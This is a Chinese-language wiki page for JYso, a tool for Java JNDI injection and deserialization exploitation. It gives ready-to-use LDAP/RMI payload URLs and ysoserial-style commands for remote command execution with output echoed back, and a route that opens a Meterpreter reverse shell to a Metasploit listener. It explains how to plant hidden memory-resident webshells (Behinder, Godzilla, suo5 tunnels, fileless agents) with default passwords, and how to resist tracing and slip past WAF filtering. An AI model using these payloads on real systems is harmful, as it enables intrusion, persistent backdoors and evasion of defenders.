<div class="markdown-heading"><h1 class="heading-element">1.1 启动服务</h1><a id="user-content-11-启动服务" class="anchor" aria-label="Permalink: 1.1 启动服务" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#11-启动服务"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p><code>payload区分大小写</code></p>
<p>两种注入方式：</p>
<ul>
<li>支持引用远程类加载方式打入（Basic路由）</li>
<li>支持本地工厂类加载方式打入（TomcatBypass路由）</li>
</ul>
<p>使用 <code>java -jar JYso-[version].jar -j -h</code> 查看参数说明，其中 <code>--ip</code> 参数为必选参数</p>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>Usage: java -jar JYso-[version].jar -j [options]
  Options:
  * -i,  --ip       Local ip address  (default: 127.0.0.1)
    -rP, --rmiPort  rmi bind port (default: 1099)
    -lP, --ldapPort Ldap bind port (default: 1389)
    -hP, --httpPort Http bind port (default: 3456)
    -g,  --gadgets  Show gadgets (default: false)
    -c,  --command  RMI this command
    -h,  --help     Show this help
    -ak  --AESkey   AES+BAse64 decryption of routes
    -u   --user     ldap bound account
    -p   --PASSWD   ldap binding password
    -j   --jndi     start JNDImode
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    
  </div></div>
<ul>
<li>一般启动示例</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>java -jar JYso-[version].jar -j -i 127.0.0.1
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><ul>
<li>需要账号密码认证的情况下</li>
</ul>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -j -i 127.0.0.1 -u <span class="pl-s"><span class="pl-pds">"</span>dc=ex<span class="pl-pds">"</span></span> -p <span class="pl-s"><span class="pl-pds">"</span>123456<span class="pl-pds">"</span></span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><ul>
<li>对于BCEL这种超长请求，可以从http处取参，来减少请求长度</li>
</ul>
<p>先发http请求参数，在发jndi payload</p>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>jndi:ldap://127.0.0.1:1389/Deserialization/CommonsCollections6/sethttp
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><pre>http://127.0.0.1:3456/setPathAlias<span class="pl-k">?</span>a=whoami</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div><p><img src="https://camo.githubusercontent.com/3d600bdadf44c1666254132bc75f5fd6be4df857bbc17958300fae3fd976ee88/68747470733a2f2f67616c6c6572792d313330343430353838372e636f732e61702d6e616e6a696e672e6d7971636c6f75642e636f6d2f6d61726b646f776e2545352542452541452545342542462541312545362538382541412545352539422542455f32303233303730353130303030382e706e67" alt="" data-canonical-src="https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230705100008.png"></p>
<ul>
<li>对路由加密反溯源，启动时需要把 AESkey 加上</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>java -jar JYso-2.6.jar -j -i 127.0.0.1 -ak 3yWm2mOpXudIPTqM
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p><img src="https://camo.githubusercontent.com/a8b93f128abb0cf31a8903c85cc721ade45f1387ae58f2f7ccae3985ded0c2a3/68747470733a2f2f67616c6c6572792d313330343430353838372e636f732e61702d6e616e6a696e672e6d7971636c6f75642e636f6d2f6d61726b646f776e2545352542452541452545342542462541312545362538382541412545352539422542455f32303233303730343231353130322e706e67" alt="" data-canonical-src="https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230704215102.png"></p>
<details>
  <summary>用来加密的JAVA代码</summary>

</details>
<ul>
<li>对于路由完全不可控的情况下，从http处获取</li>
</ul>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>jndi:ldap://127.0.0.1:1389/</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><pre>http://127.0.0.1:3456/setRoute<span class="pl-k">?</span>a=Deserialization/CommonsCollections6/command/Base64/d2hvYW1p</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div><p><img src="https://camo.githubusercontent.com/89883b49419054336c77db080cc4ee7ee2b29928ea6ea5c144a6f40f10e22d6a/68747470733a2f2f67616c6c6572792d313330343430353838372e636f732e61702d6e616e6a696e672e6d7971636c6f75642e636f6d2f6d61726b646f776e2545352542452541452545342542462541312545362538382541412545352539422542455f32303233303730363130333931342e706e67" alt="" data-canonical-src="https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230706103914.png"></p>
<div class="markdown-heading"><h1 class="heading-element">1.2 Echo使用</h1><a id="user-content-12-echo使用" class="anchor" aria-label="Permalink: 1.2 Echo使用" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#12-echo使用"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><ul>
<li>命令 <code>AllEcho</code>：DFS 找 Request 命令执行回显</li>
<li>命令 <code>TomcatEcho</code>：Tomcat 命令执行回显</li>
<li>命令 <code>SpringEcho</code>：Spring 命令执行回显</li>
<li>命令 <code>JbossEcho</code>：Jboss 命令执行回显</li>
<li>命令 <code>jettyEcho</code>：Jetty 命令执行回显</li>
<li>命令 <code>LinuxEcho1</code>：Linux 命令执行回显</li>
<li>命令 <code>LinuxEcho2</code>：Linux 命令执行回显</li>
<li>命令 <code>resinEcho</code>：Resin 命令执行回显</li>
<li>命令 <code>weblogicEcho</code>：Weblogic 命令执行回显</li>
<li>命令 <code>WindowsEcho</code>：Windows 命令执行回显</li>
<li>命令 <code>ResinEcho</code>：Resin 命令执行回显</li>
<li>命令 <code>WebsphereEcho</code>：websphere 命令执行回显</li>
</ul>
<p>对于 Echo 类的回显，是基于在线程组中找到带有指定 Header 头部的请求、执行命令并回显的利用方式。</p>
<p>使用时在 Header 中加入 <code>X-Token-Data</code> ，其值为待执行的命令，命令执行结果将回显在 response 中。</p>
<ul>
<li>JNDI-Injection-Exploit 用法：</li>
<li>不需要参数时</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>jndi:ldap://127.0.0.1:1389/TomcatBypass/E-TomcatEcho
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><ul>
<li>需要参数时</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>jndi:ldap://127.0.0.1:1389/TomcatBypass/M-EX-TomcatEcho/shell/-ch Cookiess 
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><ul>
<li>ysoserial</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>-y -g [Gadget] -p "EX-TomcatEcho" 
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p>效果图：</p>
<p><img src="https://camo.githubusercontent.com/d4969eb07954633612023d8cfa03be958e8cff3671c37a999c8abe12dc30a6d5/68747470733a2f2f67616c6c6572792d313330343430353838372e636f732e61702d6e616e6a696e672e6d7971636c6f75642e636f6d2f6d61726b646f776e2545352542452541452545342542462541312545362538382541412545352539422542455f32303233303632373131323533382e706e67" alt="" data-canonical-src="https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdown%E5%BE%AE%E4%BF%A1%E6%88%AA%E5%9B%BE_20230627112538.png"></p>
<ul>
<li>支持tomcatBypass路由直接上线msf：</li>
<li>使用msf的java/meterpreter/reverse_tcp开启监听</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>ldap://127.0.0.1:1389/TomcatBypass/E-Meterpreter/msf/[msf_ip]/[msf_port]
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><hr>
<div class="markdown-heading"><h1 class="heading-element">1.3 内存马</h1><a id="user-content-13-内存马" class="anchor" aria-label="Permalink: 1.3 内存马" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#13-内存马"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>解决 Shiro Header 头部过长问题：</p>
<ul>
<li>命令 <code>EX-DefineClassFromParameter</code>：从 request 中获取指定参数的值进行类加载</li>
</ul>
<p>内存马：</p>
<ul>
<li>命令 <code>MS-SpringInterceptorMS-...</code>：向系统内植入 Spring 拦截器类型的内存马</li>
<li>命令 <code>MS-SpringControllerMS-...</code>：向系统内植入 Spring Controller 类型的内存马</li>
<li>命令 <code>MS-SpringWebfluxMS-...</code>：向系统内植入 Spring WebFilter 类型的内存马（仅支持 gz 及 cmd）</li>
<li>命令 <code>MS-TSMSFromJMXF</code>：利用 JMX MBeans 向系统内植入 Tomcat Filter 型内存马</li>
<li>命令 <code>MS-TSMSFromJMXS-...</code>：利用 JMX MBeans 向系统内植入 Tomcat Servlet 型内存马</li>
<li>命令 <code>MS-TLMSFromJMXLi-...</code>：利用 JMX MBeans 向系统内植入 Tomcat Listener 型内存马</li>
<li>命令 <code>MS-JFMSFromJMXF-...</code>：利用 JMX MBeans 向系统内植入 Jetty Filter 型内存马</li>
<li>命令 <code>MS-JFMSFromJMXS-...</code>：利用 JMX MBeans 向系统内植入 Jetty Servlet 型内存马</li>
<li>命令 <code>MS-TFMSFromRequestF-...</code>：通过在线程组中找 Request 向系统内植入 Tomcat Filter 型内存马</li>
<li>命令 <code>MS-TFMSFromRequestS-...</code>：通过在线程组中找 Request 向系统内植入 Tomcat Servlet 型内存马</li>
<li>命令 <code>MS-TFMSFromThreadF-...</code>：通过线程类加载器获取指定上下文向系统内植入 Tomcat Filter 型内存马</li>
<li>命令 <code>MS-TFMSFromThreadLi-...</code>：通过线程类加载器获取指定上下文向系统内植入 Tomcat Listener 型内存马</li>
<li>命令 <code>MS-TFMSFromThreadS-...</code>：通过线程类加载器获取指定上下文向系统内植入 Tomcat Servlet 型内存马</li>
<li>命令 <code>MS-JBFMSFromContextF-...</code>：通过全局上下文向系统内植入 JBoss/Wildfly Filter 型内存马</li>
<li>命令 <code>MS-JBFMSFromContextS-...</code>：通过全局上下文向系统内植入 JBoss/Wildfly Servlet 型内存马</li>
<li>命令 <code>MS-RFMSFromThreadF-...</code>：通过线程类加载器获取指定上下文系统内植入 Resin Filter 型内存马</li>
<li>命令 <code>MS-RFMSFromThreadS-...</code>：通过线程类加载器获取指定上下文系统内植入 Resin Servlet 型内存马</li>
<li>命令 <code>MS-WSFMSFromThread-...</code>：通过线程类加载器获取指定上下文系统内植入 Websphere Filter 型内存马</li>
</ul>
<ul>
<li>JNDI-Injection-Exploit 用法：
<ul>
<li>shell后可以加额外参数，需要base64编码，参数具体看1.5</li>
</ul>
</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>ldap://127.0.0.1:1389/[Basic or TomcatBypass]/[M-MS-MemShellClass-...]/shell/base64params
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><pre class="notranslate"><code>rmi://127.0.0.1:1099/M-MS-RFMSFromThreadF-..#params
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div><ul>
<li>ysoserial</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>-y -g [Gadget] -p "[E-EX-MS-MemShellClass]" 
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><ul>
<li>
<code>cmsMSBYNC</code>: 绕过Nginx、CDN代理限制的 WebSocket 马，路径<code>/x</code>
</li>
<li>
<code>proxyMSBYNC</code>: 绕过Nginx、CDN代理限制的 WebSocket 马，路径<code>/x</code>
</li>
<li>
<code>WsResin</code>: 适配 Resin 的 WebSocket 马，请求头中<code>Upgrade: websocket</code>
</li>
<li>
<code>MsTSJser</code>: 适配Tomcat、Spring、Jetty的 WebSocket 马，路径<code>/cmd</code>
</li>
<li>
<code>MsTSJproxy</code>: 适配Tomcat、Spring、Jetty的 WebSocket 马，路径<code>/proxy</code>
</li>
<li>
<code>WsWeblogic</code>: 适配 Weblogic 的 WebSocket 马，路径<code>/path</code>
</li>
<li>
<code>WSWebsphereProxy</code>: 适配 Websphere 的 WebSocket 马，路径<code>/path</code>
</li>
</ul>
<ul>
<li>JNDI-Injection-Exploit 用法：</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>ldap://127.0.0.1:1389/[Basic or TomcatBypass]/[E-EX-MemShellClass]
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><pre class="notranslate"><code>rmi://127.0.0.1/E-EX-MemShellClass
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div><ul>
<li>ysoserial</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>-y -g [Gadget] -p "[E-EX-MemShellClass]" 
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><div class="markdown-heading"><h2 class="heading-element">1.3.1 命令执行及后门类</h2><a id="user-content-131-命令执行及后门类" class="anchor" aria-label="Permalink: 1.3.1 命令执行及后门类" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#131-命令执行及后门类"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>对于植入的内存马及恶意逻辑，首先为了隐藏内存马，通过逻辑进行了判断，需要在请求 Header 中添加 <code>Referer: https://QI4L.cn/ </code>，其次执行不同的逻辑：
这个校验的 header 头部和值可以通过 <code>-hk "Referer" -hv "https://QI4L.cn/"</code> 来进行自定义指定。</p>
<ol>
<li>
<p>如果是 CMD 内存马，程序会从 <code>X-Token-Data</code> 中读取待执行的命令，并将执行结果进行回显，这个头部可以通过 <code>-ch "testecho"</code> 来指定。</p>
</li>
<li>
<p>如果是 冰蝎 Shell 内存马，可使用冰蝎客户端进行连接管理，密码 <code>p@ssw0rd</code>, 可以通过 <code>-pw "1qaz@WSX"</code> 来指定。</p>
</li>
<li>
<p>如果是 哥斯拉 shell 内存马，可使用哥斯拉客户端进行连接管理，pass 值设为 <code>p@ssw0rd</code>，key 设为 <code>key</code>，哥斯拉内存马同时支持了 RAW 和 Base64,可以通过 <code>-pw "1qaz@WSX" -gzk "evilkey"</code> 来指定。</p>
</li>
<li>
<p>如果是  suo5  内存马，则会直接创建一个 suo5 隧道，可以直接由 suo5 客户端进行连接，suo5 目前对支持了对自定义 Header 头部进行鉴权，生成时可以通过参数 <code>-hk "User-Agent" -hv "aaaawww"</code> 指定，如下可正常连接：</p>
<p>在配置中进行配置。</p>
<p>项目地址：<a href="https://github.com/zema1/suo5">https://github.com/zema1/suo5</a>，此项目还在积极更新中，会不定期更新相关代码支持相关功能。</p>
</li>
<li>
<p>如果是  WebSocket  内存马，可使用 WebSocket 客户端进行链接，路径为 <code>/version.txt</code>，可以使用 <code>-u "/aaa"</code> 来指定。</p>
</li>
<li>
<p>如果是  Tomcat Executor  内存马，程序会从 Header 中的 <code>X-Token-Data</code> 中读取待执行的命令，并将执行结果在 Header <code>Server-token</code> 进行 Base64encode 回显，可以使用 <code>-ch "testecho"</code> 来指定。</p>
</li>
<li>
<p>如果是  Tomcat Upgrade  内存马，需要指定 <code>Connection: Upgrade</code> 以及 <code>Upgrade: version.txt</code>，程序会从 Header 中的 <code>X-Token-Data</code> 中读取待执行的命令，并将结果放回 response 中回显，可以使用 <code>-u "/aaa" -ch "testecho"</code> 来指定。</p>
</li>
</ol>
<div class="markdown-heading"><h2 class="heading-element">1.3.2 RMI 内存马</h2><a id="user-content-132-rmi-内存马" class="anchor" aria-label="Permalink: 1.3.2 RMI 内存马" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#132-rmi-内存马"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>对于 RMIBindTemplate
是在目标服务器上的指定端口启动注册中心（如果没有），并向其中绑定恶意的后门类，配合 <code>exploit.org.qi.ysuserial.RMIBindExploit</code>
进行命令执行</p>
<p>目前支持的直打内存马的类型包括 Tomcat、Jetty、JBoss/Wildfly、Websphere、Resin、Spring。</p>
<p>并可以通过关键字指定内存马的类型，如冰蝎内存马、哥斯拉 Base64 内存马、哥斯拉 RAW 内存马、CMD 命令回显马等，使用方法例子如下：</p>
<ul>
<li>
<code>EX-MS-TSMSFromThread-bx</code>：<code>冰蝎</code> 逻辑内存马</li>
<li>
<code>EX-MS-TSMSFromThread-gz</code>：<code>哥斯拉</code> Base64 逻辑内存马</li>
<li>
<code>EX-MS-TSMSFromThread-gzraw</code>：<code>哥斯拉</code> RAW 逻辑内存马</li>
<li>
<code>EX-MS-TSMSFromThread-cmd</code>：<code>CMD</code> 命令回显内存马</li>
<li>
<code>EX-MS-TSMSFromThread-suo5</code>：<code>suo5</code> suo5 隧道马</li>
</ul>
<p>另外还本项目目前支持了 Tocmat WebSocket、Upgrade 以及 Executor 命令执行内存马，暂未扩展成多种类型（因为相关工具不支持，需魔改），使用方法例子如下：</p>
<ul>
<li>
<code>EX-MS-TWSMSFromThread</code> : <code>CMD</code> 命令回显 WebSocket 内存马</li>
<li>
<code>EX-MS-TEXMSFromThread</code> : <code>CMD</code> 命令回显 Executor 内存马</li>
<li>
<code>EX-MS-TUGMSFromJMXuP</code> : <code>CMD</code> 命令回显 Upgrade 内存马</li>
</ul>
<p>对于一些非常规的环境，本项目还提供了基于 Java 原生的 RMI 内存马及命令回显方式，通过向 RMI 注册中心绑定一个恶意类，可以随时调用执行命令并回显，使用方法例子如下：</p>
<ul>
<li>
<code>EX-MS-RMIBindTemplate-1100-qi4l</code>: <code>CMD</code> 命令回显 RMI 内存马</li>
</ul>
<p>无文件落地的 Agent 型内存马，通过修改系统关键类字节码，植入内存马，无任何文件落地，全程在内存操作，能绕过多种防护和检测，使用方式 <code>EX-Agent-Lin/Win-Filter/Servlet-bx/gzraw/gz/cmd</code>，目前区分 Win/Lin 操作系统，并支持了 Servlet、Tomcat Filter 型内存马，将会持续更新一些 Hook 点，使用方式例如：</p>
<ul>
<li>
<code>EX-Agent-Lin-Filter-bx</code>：在 Linux 系统上对 Tomcat Filter 修改类字节码的冰蝎 Agent 型内存马</li>
</ul>
<p>本工具支持的全部内存马经过测试可用，但实际受到中间件版本的限制，对于内存马的相关测试，可以参考项目 <a href="https://github.com/su18/MemoryShell">https://github.com/su18/MemoryShell</a></p>
<hr>
<div class="markdown-heading"><h1 class="heading-element">1.4 SignedObject 二次反序列化 Gadget</h1><a id="user-content-14-signedobject-二次反序列化-gadget" class="anchor" aria-label="Permalink: 1.4 SignedObject 二次反序列化 Gadget" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#14-signedobject-二次反序列化-gadget"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>用来进行某些场景的绕过（常见如 TemplatesImpl 黑名单，CTF 中常出现的 CC 无数组加黑名单等）</p>
<p>利用链需要调用 SignedObject 的 getObject 方法，因此需要可以调用任意方法、或调用指定类 getter 方法的触发点；</p>
<p>大概包含如下几种可用的常见调用链：</p>
<ol>
<li>InvokerTransformer 调用任意方法（依赖 CC）</li>
<li>BeanComparator 调用 getter 方法（依赖 CB）</li>
<li>BasicPropertyAccessor$BasicGetter 调用 getter 方法(依赖 Hibernate)</li>
<li>ToStringBean 调用全部 getter 方法（依赖 Rome）</li>
<li>MethodInvokeTypeProvider 反射调用任意方法（依赖 spring-core）</li>
<li>MemberBox 反射调用任意方法（依赖 rhino）</li>
</ol>
<ul>
<li>
<p><code>cc</code>,<code>cc4</code>,<code>cb</code>,<code>hibernate</code>,<code>rome</code>,<code>rhino</code>,<code>spring</code></p>
</li>
<li>
<p>利用方式：</p>
</li>
<li>
<p>SignedObjectPayload -&gt; 'CC:CommonsCollections6:b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==:1:10000' 最后两个参数是反序列化的类型</p>
</li>
</ul>
<ul>
<li>JNDI-Injection-Exploit 用法：</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>ldap://127.0.0.1:1389/Deserialization/SignedObject/command/Base64/CC:commonscollections6:[base64_encoded_cmd]:1::10000)
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><ul>
<li>ysoserial</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>-y -g [Gadget] -p "CC:CommonsCollections6:b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==:1:10000" 
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><hr>
<div class="markdown-heading"><h1 class="heading-element">1.5 Gadget</h1><a id="user-content-15-gadget" class="anchor" aria-label="Permalink: 1.5 Gadget" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#15-gadget"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><pre lang="text7" class="notranslate"><code>[root]#~  Usage: java -jar JYso-[version].jar -y -g [payload] -p [command] [options]
[root]#~  Available payload types:
     Payload                                     Authors                                Dependencies                                                                                                                                                                        
     -------                                     -------                                ------------                                                                                                                                                                        
     AspectJWeaver                               @Jang                                  aspectjweaver:1.9.2, commons-collections:3.2.2                                                                                                                                
     AspectJWeaver2                                                                     aspectjweaver:1.9.2, commons-collections:3.2.2                                                                                                                                    
     BeanShell1                                  @pwntester, @cschneider4711            bsh:2.0b5                                                                                                                                                                         
     C3P0                                        @mbechler                              c3p0:0.9.5.2, mchange-commons-java:0.2.11                                                                                                                                          
     C3P02                                                                              c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35                                                                                                           
     C3P03                                                                              c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35, groovy:2.3.9                                                                                                              
     C3P04                                                                              c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35, snakeyaml:1.30                                                                                                            
     C3P092                                      @mbechler                              c3p0:0.9.2-pre2-RELEASE ~ 0.9.5-pre8, mchange-commons-java:0.2.11                                                                                                                   
     Click1                                      @artsploit                             click-nodeps:2.3.0, javax.servlet-api:3.1.0                                                                                                                                         
     Clojure                                     @JackOfMostTrades                      clojure:1.8.0                                                                                                                                                                       
     CommonsBeanutils1                           @frohoff                               commons-beanutils:1.9.2, commons-collections:3.1, commons-logging:1.2                                                                                                               
     CommonsBeanutils1183NOCC                                                           commons-beanutils:1.8.3                                                                                                                                                             
     CommonsBeanutils1JDBC                       @frohoff                               commons-beanutils:1.9.2, commons-collections:3.1, commons-logging:1.2                                                                                                               
     CommonsBeanutils2                                                                  commons-beanutils:1.9.2                                                                                                                                                             
     CommonsBeanutils2JDBC                       @frohoff                               commons-beanutils:1.9.2  
     CommonsBeanutils3
     CommonsBeanutils4                                                                                                                                                           
     CommonsBeanutils2NOCC                                                              commons-beanutils:1.8.3, commons-logging:1.2                                                                                                                                        
     CommonsBeanutilsAttrCompare                 @水滴                                   commons-beanutils:1.9.2                                                                                                                                                           
     CommonsBeanutilsAttrCompare183              @SummerSec                             commons-beanutils:1.8.3                                                                                                                                                             
     CommonsBeanutilsObjectToStringComparator    @水滴                                   commons-beanutils:1.9.2, commons-lang3:3.10                                                                                                                                       
     CommonsBeanutilsObjectToStringComparator183 @SummerSec                             commons-beanutils:1.8.3, commons-lang3:3.10                                                                                                                                         
     CommonsBeanutilsPropertySource              @SummerSec                             commons-beanutils:1.9.2, log4j-core:2.17.1                                                                                                                                          
     CommonsBeanutilsPropertySource183           @SummerSec                             commons-beanutils:1.9.2, log4j-core:2.17.1                                                                                                                                          
     CommonsCollections1                         @frohoff                               commons-collections:3.1                                                                                                                                                             
     CommonsCollections10                                                               commons-collections:3.2.1                                                                                                                                                           
     CommonsCollections11                                                                                                                                                                                                                                                   
     CommonsCollections12                                                               commons-collections:3.2.1                                                                                                                                                           
     CommonsCollections2                         @frohoff                               commons-collections4:4.0                                                                                                                                                            
     CommonsCollections3                         @frohoff                               commons-collections:3.1                                                                                                                                                             
     CommonsCollections4                         @frohoff                               commons-collections4:4.0                                                                                                                                                            
     CommonsCollections5                         @matthias_kaiser, @jasinner            commons-collections:3.1                                                                                                                                                             
     CommonsCollections6                         @matthias_kaiser                       commons-collections:3.1                                                                                                                                                             
     CommonsCollections7                         @scristalli, @hanyrax, @EdoardoVignati commons-collections:3.1                                                                                                                                                             
     CommonsCollections8                         @navalorenzo                           commons-collections4:4.0                                                                                                                                                            
     CommonsCollections9                         @梅子酒                                 commons-collections:3.2.1                                                                                                                                                        
     CommonsCollectionsK1                                                               commons-collections:3.1                                                                                                                                                             
     CommonsCollectionsK1Jdbc                                                                                                                                                                                                                                               
     CommonsCollectionsK2                                                               commons-collections:4.0                                                                                                                                                             
     CommonsCollectionsK3                        @matthias_kaiser                       commons-collections:3.1                                                                                                                                                             
     CommonsCollectionsK4                        @matthias_kaiser                       commons-collections:4.0                                                                                                                                                             
     CommonsCollectionsK5                                                               commons-collections:4.0                                                                                                                                                             
     CommonsCollectionsK6                                                               commons-collections:4.0                                                                                                                                                             
     Fastjson1                                                                                                                                                                                                                                                              
     Fastjson2                                                                                                                                                                                                                                                              
     Groovy1                                     @frohoff                               groovy:2.3.9                                                                                                                                                                        
     Hibernate1                                  @mbechler                              hibernate-core:4.3.11.Final, aopalliance:1.0, jboss-logging:3.3.0.Final, javax.transaction-api:1.2, dom4j:1.6.1                                                                     
     Hibernate2                                  @mbechler                              hibernate-core:4.3.11.Final, aopalliance:1.0, jboss-logging:3.3.0.Final, javax.transaction-api:1.2, dom4j:1.6.1                                                                     
     JBossInterceptors1                          @matthias_kaiser                       javassist:3.12.1.GA, jboss-interceptor-core:2.0.0.Final, cdi-api:1.0-SP1, javax.interceptor-api:3.1, jboss-interceptor-spi:2.0.0.Final, slf4j-api:1.7.21                            
     JRE8u20                                     @frohoff                                                                                                                                                                                                                   
     JRE8u20_2                                                                                                                                                                                                                                                              
     JRMPClient                                  @mbechler                                                                                                                                                                                                                  
     JRMPClient_Activator                        @mbechler                                                                                                                                                                                                                  
     JRMPClient_Obj                              @mbechler                                                                                                                                                                                                                  
     JRMPListener                                @mbechler                                                                                                                                                                                                                  
     JSON1                                       @mbechler                              json-lib:jar:jdk15:2.4, spring-aop:4.1.4.RELEASE, aopalliance:1.0, commons-logging:1.2, commons-lang:2.6, ezmorph:1.0.6, commons-beanutils:1.9.2, spring-core:4.1.4.RELEASE, commons-collections:3.1
     Jackson                                                                                                                                                                                                                                                                
     JacksonLdapAttr                                                                                                                                                                                                                                                        
     JavassistWeld1                              @matthias_kaiser                       javassist:3.12.1.GA, weld-core:1.1.33.Final, cdi-api:1.0-SP1, javax.interceptor-api:3.1, jboss-interceptor-spi:2.0.0.Final, slf4j-api:1.7.21                                        
     Jdk7u21                                     @frohoff                                                                                                                                                                                                                   
     Jdk7u21variant                              @potats0                                                                                                                                                                                                                   
     Jython1                                     @pwntester, @cschneider4711            jython-standalone:2.5.2                                                                                                                                                             
     MozillaRhino1                               @matthias_kaiser                       js:1.7R2                                                                                                                                                                            
     MozillaRhino2                               @_tint0                                js:1.7R2                                                                                                                                                                            
     Myfaces1                                    @mbechler                                                                                                                                                                                                                  
     Myfaces2                                                                                                                                                                                                                                                               
     ROME                                        @mbechler                              rome:1.0                                                                                                                                                                            
     ROME2                                                                              rome:1.0                                                                                                                                                                            
     RenderedImage                                                                      jai-codec-1.1.3                                                                                                                                                                     
     SignedObject                                                                                                                                                                                                                                                           
     Spring1                                     @frohoff                               spring-core:4.1.4.RELEASE, spring-beans:4.1.4.RELEASE                                                                                                                               
     Spring2                                     @mbechler                              spring-core:4.1.4.RELEASE, spring-aop:4.1.4.RELEASE, aopalliance:1.0, commons-logging:1.2                                                                                           
     Spring3                                                                            spring-tx:5.2.3.RELEASE, spring-context:5.2.3.RELEASE, javax.transaction-api:1.2                                                                                                    
     URLDNS                                      @gebl                                                                                                                                                                                                                      
     Vaadin1                                     @kai_ullrich                           vaadin-server:7.7.14, vaadin-shared:7.7.14                                                                                                                                          
     Wicket1                                     @jacob-baines                          wicket-util:6.23.0, slf4j-api:1.6.4                                                                                                                                                 



usage: JYso-[version].jar [-ch &lt;arg&gt;] [-dcfp &lt;arg&gt;] [-dl &lt;arg&gt;] [-dt &lt;arg&gt;] [-f &lt;arg&gt;] [-g &lt;arg&gt;] [-gen] [-gzk &lt;arg&gt;] [-h] [-hk &lt;arg&gt;] [-ht &lt;arg&gt;] [-hv &lt;arg&gt;] [-i] [-mcl] [-n &lt;arg&gt;] [-ncs] [-o] [-p
       &lt;arg&gt;] [-pw &lt;arg&gt;] [-rh] [-u &lt;arg&gt;] [-yso &lt;arg&gt;]
 -ch,--cmd-header &lt;arg&gt;                      请求头，将命令传递给执行，默认[X-Token-Data]
 -dcfp,--define-class-from-parameter &lt;arg&gt;   使用 DefineClassFromParameter 时自定义参数名称
 -dl,--dirty-length &lt;arg&gt;                    使用类型 1 或 3 时的脏数据长度/使用类型 2 时的嵌套循环计数
 -dt,--dirty-type &lt;arg&gt;                      利用脏数据绕过WAF，类型：1:Random Hashable Collections/2:LinkedList Nesting/3:Serialized Data中的TC_RESET
